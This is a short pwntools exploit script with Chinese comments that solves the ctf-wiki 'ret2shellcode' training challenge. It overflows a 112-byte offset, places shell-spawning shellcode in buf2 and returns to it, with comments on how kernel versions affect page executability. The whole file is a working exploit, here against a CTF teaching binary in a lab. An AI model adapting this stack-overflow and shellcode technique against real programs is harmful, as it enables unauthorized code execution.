#!/usr/bin/env python3
# ret2shellcode
# 目标二进制：ctf-wiki/ctf-challenges  pwn/stackoverflow/ret2shellcode/ret2shellcode-example/ret2shellcode
#             （与课件地址一致：偏移 0x6c+4 = 112，buf2 = 0x0804a080）
#
# 原题二进制 GNU_STACK=RWX，而 .bss 在 RW 段里（不是可执行段）。
#   - 内核 < 5.8：可执行栈会触发 READ_IMPLIES_EXEC，所有可读页也被映射成可执行，
#     所以直接跳到 buf2 就能执行 shellcode（课件/官方 exp 的写法）；
#   - 内核 >= 5.8：只有栈可执行，buf2 是 NX，跳过去会段错误。
# 本实验用 5.4 内核，所以下面就是官方写法。
from pwn import *
import os

context.arch = 'i386'
context.log_level = 'info'

os.chdir(os.path.dirname(os.path.abspath(__file__)))   # 允许从任意目录运行
elf = ELF('./ret2shellcode')
buf2 = elf.symbols['buf2']          # 原题：0x0804a080

shellcode = asm(shellcraft.sh())
assert len(shellcode) <= 100, 'strncpy 只复制 100 字节，shellcode 不能超长'

offset = 112                        # 0x6c + 4
payload = shellcode.ljust(offset, b'A') + p32(buf2)

io = process('./ret2shellcode')
io.recvuntil(b'No system for you this time !!!')
io.sendline(payload)
io.interactive()
